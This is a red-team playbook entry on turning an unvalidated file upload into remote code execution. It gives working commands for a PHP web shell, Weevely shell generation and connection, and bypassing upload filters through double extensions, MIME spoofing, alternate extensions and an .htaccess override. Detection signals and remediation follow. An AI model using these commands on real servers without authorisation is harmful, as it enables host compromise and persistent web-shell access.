---
id: WEB-FILEUPLOAD
title: "File Upload to Remote Code Execution"
category: web-application
attack: ["T1190", "T1505.003"]
platforms: ["web", "linux", "windows"]
tags: ["file-upload", "webshell", "rce", "bypass"]
tools: ["weevely", "burpsuite", "curl"]
risk: high
---
# File Upload to Remote Code Execution

> **ATT&CK:** T1190, T1505.003 · **Category:** Web Application (VAPT) · **Platforms:** web, linux, windows · **OPSEC risk:** high

## Overview

When an upload feature fails to validate file type/content and stores files in a web-executable location, an attacker uploads a server-side script (PHP, JSP, ASPX) and requests it to obtain code execution - a web shell. This is a direct path from low-privilege web access to RCE on the host and is a classic foothold in red-team and VAPT work. Exploitation usually requires defeating client-side and weak server-side filters.

## Commands

```bash
# Minimal PHP web shell; command passed via the cmd query parameter.
echo '<?php system($_GET["cmd"]); ?>' > shell.php
# Generate an obfuscated, password-protected PHP shell for a stealthier foothold.
weevely generate <PASSWORD> shell.php
# Connect to the uploaded Weevely shell for an interactive session.
weevely https://<TARGET>/uploads/shell.php <PASSWORD>
# Trigger the plain web shell and run a command to confirm execution.
curl "https://<TARGET>/uploads/shell.php?cmd=id"
# Bypass extension/Content-Type checks with a double extension and spoofed MIME type.
curl -s https://<TARGET>/upload -F 'file=@shell.php;filename=shell.php.jpg;type=image/jpeg'
# Use handler-mapped extensions when the primary one is blocklisted.
# Try alternate executable extensions: shell.phtml .php5 .phar (PHP); shell.jsp.;  .aspx
# On misconfigured Apache, force the server to execute image-extension files as PHP.
# Upload .htaccess: AddType application/x-httpd-php .jpg
```

## Detection & OPSEC

This is one of the most detectable footholds. The uploaded file lands on disk and is caught by file-integrity monitoring (new/modified file in the web root), AV, and EDR web-shell signatures (NeoPI/YARA entropy and keyword rules). The decisive signal is process lineage: the web server/app-pool identity (www-data, apache, w3wp.exe, php-fpm) spawning a shell (sh, bash, cmd.exe, powershell) - a high-fidelity EDR alert (Windows 4688 / Sysmon 1, Linux auditd execve). Access logs show POSTs to the upload endpoint followed by GETs to an unusual file in the upload directory. Weevely's traffic is obfuscated but the on-disk artifact and child processes remain.

## Remediation

Validate files by parsing their content/magic bytes, not by extension or client-supplied Content-Type; enforce an allowlist of permitted types. Store uploads outside the web root or in object storage served from a separate, non-executable domain, and disable script execution in the upload directory (e.g. php_admin_flag engine off, remove handler mappings). Randomize stored filenames and strip user-controlled extensions. Scan with AV/EDR, cap file size, and run the web tier as a low-privileged account. Monitor for web-server processes spawning shells and for new executable files in served paths.

## References

- https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload
- https://attack.mitre.org/techniques/T1505/003/
- https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html

